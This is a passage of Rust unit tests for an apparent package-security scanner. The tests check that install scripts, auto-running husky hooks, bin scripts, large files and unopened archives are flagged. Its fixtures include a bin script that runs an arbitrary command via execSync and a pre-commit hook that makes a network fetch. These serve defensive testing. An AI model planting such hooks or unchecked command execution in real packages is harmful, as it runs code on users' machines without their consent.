    fn quick_finds_a_payload_one_require_away_from_the_hook() {
        let b = brief(&analyze_files(hook_project(), &quick()).unwrap());
        assert_eq!(b.verdict, Verdict::Review);
        assert_eq!(b.scope, Scope::Quick);
        assert!(!b.complete);
        let kinds: Vec<_> = b.reasons.iter().map(|r| r.kind).collect();
        assert!(kinds.contains(&ReasonKind::InstallScript));
        assert!(kinds.contains(&ReasonKind::InstallTimeEffect));
        let q = b.reasons.iter().find(|r| r.kind == ReasonKind::QuickScope).unwrap();
        assert_eq!(q.count, 2);
    }

    #[test]
    fn a_quick_scan_never_says_nothing_found() {
        let files = vec![file("package.json", r#"{"name":"a"}"#), file("index.js", "console.log(1);
")];
        let b = brief(&analyze_files(files, &quick()).unwrap());
        assert_eq!(b.verdict, Verdict::Incomplete);
        assert!(!b.complete);
        assert_eq!(b.scope, Scope::Quick);

        // Even when no file is left unread, the scope alone keeps it from saying nothing_found.
        let only = brief(&analyze_files(vec![file("package.json", r#"{"name":"a"}"#)], &quick()).unwrap());
        assert_eq!(only.verdict, Verdict::Incomplete);
    }

    #[test]
    fn a_quick_scan_ignores_main_and_bin_but_the_full_run_reads_everything() {
        let files = vec![
            file("package.json", r#"{"name":"a","main":"lib/main.js"}"#),
            file("lib/main.js", "console.log(1);
"),
        ];
        let q = analyze_files(files.clone(), &quick()).unwrap();
        assert_eq!(q.overview.files_analysed, 0);
        let full = analyze_files(files, &RunOptions::default()).unwrap();
        assert_eq!(full.overview.files_analysed, 1);
        assert_eq!(full.header.scope, Scope::Full);
        assert_eq!(brief(&full).scope, Scope::Full);
    }

    #[test]
    fn quick_follows_nested_package_json_and_import_cycles() {
        let files = vec![
            file("package.json", r#"{"name":"root"}"#),
            file("packages/a/package.json", r#"{"name":"a","scripts":{"install":"node i.js"}}"#),
            file("packages/a/i.js", "require('./j.js');
"),
            file("packages/a/j.js", "require('./i.js');
"),
        ];
        let r = analyze_files(files, &quick()).unwrap();
        assert_eq!(r.overview.files_analysed, 2);
        assert_eq!(brief(&r).verdict, Verdict::Review);
    }

    #[test]
    fn a_bin_script_without_an_extension_is_analysed() {
        let script = "#!/usr/bin/env node\nrequire('child_process').execSync(process.argv[2]);\n";
        let report = analyze_files(
            vec![file("package.json", r#"{"name":"x","bin":{"x":"bin/x"}}"#), file("bin/x", script)],
            &RunOptions::default(),
        )
        .unwrap();
        assert_eq!(report.overview.files_analysed, 1);
        assert!(report.entry_points.issues.is_empty(), "{:?}", report.entry_points.issues);
    }

    #[test]
    fn a_javascript_husky_hook_still_counts_as_running_by_itself() {
        let b = run(
            vec![file("a.js", "1"), file(".husky/pre-commit", "#!/usr/bin/env node\nfetch('http://x')\n")],
            &RunOptions::default(),
        );
        assert!(b.reasons.iter().any(|r| r.kind == ReasonKind::AutoRunNotAnalysed), "{:?}", b.reasons);
    }

    #[test]
    fn a_large_picture_does_not_make_the_report_incomplete_but_large_code_does() {
        let mut opts = RunOptions::default();
        opts.limits.max_file_bytes = 100;
        let big = "x".repeat(200);
        let b = run(vec![file("a.js", "1"), file("art/show.gif", &big), file("lib/x.rlib", &big)], &opts);
        assert_eq!(b.verdict, Verdict::NothingFound, "{:?}", b.reasons);
        for name in ["big.js", "data.json", "tool", ".env"] {
            let b = run(vec![file("a.js", "1"), file(name, &big)], &opts);
            assert_eq!(b.verdict, Verdict::Incomplete, "{name}: {:?}", b.reasons);
        }
        // A large archive is still an archive nobody opened.
        let b = run(vec![file("a.js", "1"), file("v.zip", &big)], &opts);
        assert!(b.reasons.iter().any(|r| r.kind == ReasonKind::ArchiveNotOpened), "{:?}", b.reasons);
    }
}
